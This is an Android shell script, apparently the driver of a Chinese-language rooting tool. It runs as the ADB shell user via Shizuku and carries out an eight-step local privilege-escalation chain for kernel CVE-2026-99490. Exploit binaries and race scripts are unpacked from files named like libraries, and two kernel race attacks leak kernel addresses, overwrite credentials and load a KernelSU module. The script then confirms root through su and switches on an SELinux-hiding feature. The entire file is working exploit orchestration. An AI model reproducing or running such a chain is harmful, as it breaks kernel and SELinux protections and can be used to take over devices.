#!/system/bin/sh
# 小鲸提权工具 (CVE-2026-99490 / PD2463, kernel g74f250df7ca1)
# Runs as ADB shell (uid 2000, u:r:shell:s0) via Shizuku.
# Usage: sh librunner.so <manager_package> <app_package>
set -u

SRC=${0%/*}
D=/data/local/tmp/iq15/99490
WORK=$D/work
TOOLS=$D/tools
MANAGER=${1:-com.sukisu.nova}
APP_PKG=${2:-com.rish.root99490}
PROFILE=$WORK/p99490.txt
BIN=$TOOLS/cve99490
CHAIN_ENV=$WORK/chain.env
BOOT_MARKER=/data/local/tmp/p99490.boot
POISON_MARKER=/data/local/tmp/p99490.poison

bid=""
say() { echo "$@"; }
poison() { [ -n "${bid:-}" ] && echo "$bid" > "$POISON_MARKER" 2>/dev/null; }
fail() { echo "FAIL: $*"; exit 10; }
fail_poison() { poison; fail "$*"; }

case "$MANAGER" in
    com.sukisu.nova|me.weishu.kernelsu) : ;;
    *) fail "不支持的管理器：$MANAGER" ;;
esac

say "== 小鲸提权工具 =="
say "uid=$(id -u) context=$(cat /proc/self/attr/current 2>/dev/null) release=$(uname -r)"
if [ "$(id -u)" != "2000" ]; then
    fail "必须由 Shizuku 以 shell (uid 2000) 运行，当前 uid=$(id -u)"
fi
case "$(cat /proc/self/attr/current 2>/dev/null)" in
    u:r:shell:s0*) : ;;
    *) fail "当前 SELinux 上下文不是 u:r:shell:s0，请用 Shizuku 的 ADB 模式（而非 root 模式）启动" ;;
esac

say "== 1/8 部署工具 =="
mkdir -p "$D/tools" "$D/work" || fail "无法创建 $D"
chmod 777 "$D" "$D/tools" "$D/work" 2>/dev/null || true
cp "$SRC/libcve99490.so" "$TOOLS/cve99490" || fail "复制 cve99490 失败"
cp "$SRC/libbindko.so" "$TOOLS/bindko" || fail "复制 bindko 失败"
chmod 755 "$TOOLS/cve99490" "$TOOLS/bindko" || fail "chmod 工具失败"
cp "$SRC/librace_common.so" "$WORK/race_common.sh" || fail "复制 race_common.sh 失败"
cp "$SRC/librace_a.so" "$WORK/race_a.sh" || fail "复制 race_a.sh 失败"
cp "$SRC/librace_b.so" "$WORK/race_b.sh" || fail "复制 race_b.sh 失败"
cp "$SRC/libko_probe.so" "$WORK/ko_probe.sh" || fail "复制 ko_probe.sh 失败"
cp "$SRC/libpkl_gen.so" "$WORK/pkl_gen.sh" || fail "复制 pkl_gen.sh 失败"
cp "$SRC/libprecheck.so" "$WORK/precheck.sh" || fail "复制 precheck.sh 失败"
cp "$SRC/libprofile.so" "$WORK/p99490.txt" || fail "复制 profile 失败"
cp "$SRC/libchainenv.so" "$WORK/chain.env" || fail "复制 chain.env 失败"
cp "$SRC/libbindtable.so" "$WORK/bind_table.txt" || fail "复制 bind_table 失败"
chmod 755 "$WORK"/*.sh 2>/dev/null
chmod 644 "$WORK/p99490.txt" "$WORK/chain.env" "$WORK/bind_table.txt" 2>/dev/null
sed "s/^MANAGER_PACKAGE=.*/MANAGER_PACKAGE=$MANAGER/" "$WORK/chain.env" > "$WORK/chain.env.tmp" \
    && mv "$WORK/chain.env.tmp" "$WORK/chain.env" || fail "写入 chain.env 失败"
export D WORK TOOLS PROFILE BIN CHAIN_ENV BOOT_MARKER POISON_MARKER MANAGER_PACKAGE="$MANAGER"
export APP_PKG

. "$CHAIN_ENV"

say "== 2/8 环境检查 =="
[ -f "$PROFILE" ] || fail "缺少 profile"
[ -x "$BIN" ] || fail "cve99490 不可执行"
pr=$(sed -n 's/^release=//p' "$PROFILE" 2>/dev/null | head -1)
[ "$pr" = "$RELEASE" ] || fail "profile release 不匹配：profile=$pr chain=$RELEASE"
[ "$(uname -r)" = "$RELEASE" ] || fail "内核不匹配：当前 $(uname -r)，工具面向 $RELEASE。请先升级系统到目标版本再运行。"
if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    fail "kernelsu 已加载。本工具只能在干净开机（未 root）时运行，请重启后再试。"
fi
md=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)
if [ -n "$md" ] && [ "$md" != "0" ]; then fail "modules_disabled=$md，拒绝运行"; fi
[ -w /dev/uhid ] || fail "/dev/uhid 不可写，Shizuku 需要以 ADB shell 方式启动（需要 uhid 组）"
pov=$(cat /proc/sys/kernel/panic_on_warn 2>/dev/null)
if [ -n "$pov" ] && [ "$pov" != "0" ]; then fail "panic_on_warn=$pov，拒绝运行"; fi
if [ "$(getenforce 2>/dev/null)" != "Enforcing" ]; then fail "当前 SELinux 不是 Enforcing，请重启后再试"; fi
if ! pm path "$MANAGER" >/dev/null 2>&1; then fail "未安装管理器 $MANAGER"; fi
bid=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
[ -n "$bid" ] || fail "读不到 boot_id"
if [ "$(cat "$POISON_MARKER" 2>/dev/null)" = "$bid" ]; then
    fail "本次开机已经失败过（$POISON_MARKER = $bid），为避免污染必须重启后再试"
fi
pre_out=$(sh "$WORK/precheck.sh" 2>&1)
echo "$pre_out"
if ! printf '%s\n' "$pre_out" | grep -qx 'state=eligible'; then
    fail "预检查未通过，请重启后再试"
fi

say "== 3/8 提取管理器 KO =="
sh "$WORK/ko_probe.sh" "$MANAGER" "$WORK" > "$WORK/ko_probe.out" 2>&1
ko_rc=$?
cat "$WORK/ko_probe.out"
[ "$ko_rc" -eq 0 ] || fail "管理器 KO 提取失败（rc=$ko_rc）"
[ -f "$WORK/ko_src.ko" ] || fail "提取后没有 ko_src.ko"
[ -f "$WORK/ksud" ] || fail "提取后没有 ksud"
ko_size=$(wc -c < "$WORK/ko_src.ko" | tr -d ' ')
[ "${ko_size:-0}" -gt 100000 ] || fail "提取的 KO 大小异常：$ko_size"
chmod 755 "$WORK/ksud" 2>/dev/null

say "== 4/8 第一次 race（race A）=="
rm -f "$WORK/race_a.log" "$WORK/race_a.done" "$WORK/race_a.state"
echo "$bid" > "$BOOT_MARKER" || fail "无法写入 boot marker"
chmod 644 "$BOOT_MARKER" 2>/dev/null
sh "$WORK/race_a.sh"
ra_rc=$?
say "race A 退出码=$ra_rc"
[ -f "$WORK/race_a.log" ] && tail -n 20 "$WORK/race_a.log"
if ! grep -q 'WTRACE reclaim=true' "$WORK/race_a.log" 2>/dev/null; then
    poison; fail "race A 未命中（本 boot 已标记为 poisoned，请重启后再试）"
fi
if ! grep -q 'WTRACE P3CRED done' "$WORK/race_a.log" 2>/dev/null; then
    poison; fail "race A 未完成 cred（本 boot 已标记为 poisoned，请重启后再试）"
fi
if ! grep -q 'WTRACE done' "$WORK/race_a.log" 2>/dev/null; then
    poison; fail "race A 未正常收尾（本 boot 已标记为 poisoned，请重启后再试）"
fi
slide=$(sed -n 's/.*WTRACE pad=.*slide=\(0x[0-9a-fA-F]*\).*/\1/p' "$WORK/race_a.log" | tail -1)
kobj=$(sed -n 's/.*GATELEAK kobj=\(0x[0-9a-fA-F]*\).*/\1/p' "$WORK/race_a.log" | tail -1)
[ -n "$slide" ] || { poison; fail "race A 日志里找不到 slide（poisoned）"; }
[ -n "$kobj" ] || { poison; fail "race A 日志里找不到 GATELEAK kobj（poisoned）"; }
phle=$("$TOOLS/bindko" --phle "$kobj") || { poison; fail "无法计算 PHLE（poisoned）"; }
case "$phle" in
    0x[0-9a-fA-F]*) : ;;
    *) poison; fail "PHLE 格式异常：$phle（poisoned）" ;;
esac
say "slide=$slide phle=$phle"
printf 'slide=%s\nphle=%s\n' "$slide" "$phle" > "$WORK/race_a.state"

say "== 5/8 绑定管理器 KO =="
"$TOOLS/bindko" "$WORK/ko_src.ko" "$WORK/bind_table.txt" "$PROFILE" "$slide" "$WORK/ko_bound.ko" "/data/local/tmp/p99490"
bind_rc=$?
[ "$bind_rc" -eq 0 ] || { poison; fail "绑定 KO 失败（rc=$bind_rc，poisoned）"; }
[ -f "$WORK/ko_bound.ko" ] || { poison; fail "没有产出 ko_bound.ko（poisoned）"; }

say "== 6/8 生成 pkl 包名表 =="
sh "$WORK/pkl_gen.sh" "$WORK/pkl" "/data/local/tmp/p99490" "$APP_PKG" "-" "$MANAGER" "$WORK/ko_bound.ko"
pkl_rc=$?
[ "$pkl_rc" -eq 0 ] || { poison; fail "pkl 生成失败（rc=$pkl_rc，poisoned）"; }

say "== 7/8 第二次 race（race B / 加载内核模块）=="
rm -f "$WORK/race_b.log" "$WORK/race_b.done"
sh "$WORK/race_b.sh" "$phle"
rb_rc=$?
say "race B 退出码=$rb_rc"
[ -f "$WORK/race_b.log" ] && tail -n 25 "$WORK/race_b.log"
# Success is the module actually being live.  The harness prints
# "WTRACE FINIT kernelsu_live=true" after finit_module; accept either that or
# the module showing up in /proc/modules.  Do NOT depend on exact log spacing.
loaded=no
if grep -q 'kernelsu_live=true' "$WORK/race_b.log" 2>/dev/null; then loaded=yes; fi
if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then loaded=yes; fi
if [ "$loaded" != yes ]; then
    poison; fail "内核模块未加载成功（本 boot 已标记为 poisoned，请重启后再试）"
fi

say "== 8/8 验证 =="
grep '^kernelsu ' /proc/modules 2>/dev/null
ROOT_SU=""
if [ -x /data/adb/ksu/bin/su ]; then ROOT_SU=/data/adb/ksu/bin/su
elif [ -x /system/bin/su ]; then ROOT_SU=/system/bin/su
fi
[ -n "$ROOT_SU" ] || fail_poison "内核模块已加载但找不到 su"
root_id=$("$ROOT_SU" -c id 2>&1)
echo "$root_id"
case "$root_id" in
    *"uid=0(root)"*) : ;;
    *) fail_poison "su 自检失败（poisoned）：$root_id" ;;
esac
"$ROOT_SU" -c 'setenforce 1' >/dev/null 2>&1 || true
enf=$(getenforce 2>/dev/null)
say "SELinux=$enf"
if [ "$enf" != "Enforcing" ]; then fail_poison "SELinux 未恢复为 Enforcing（当前 ${enf:-unknown}），请立即手动 setenforce 1 或重启"; fi
if [ -x "$WORK/ksud" ]; then
    "$ROOT_SU" -c "$WORK/ksud feature set selinux_hide 1" >/dev/null 2>&1 || true
    "$ROOT_SU" -c "$WORK/ksud feature save" >/dev/null 2>&1 || true
    fh=$("$ROOT_SU" -c "$WORK/ksud feature get selinux_hide" 2>/dev/null | head -1)
    [ -n "$fh" ] && say "$fh"
fi
say "内存："
grep -E '^(MemAvailable|Slab):' /proc/meminfo 2>/dev/null
rm -f "$BOOT_MARKER" 2>/dev/null
say "RESULT_OK"
exit 0
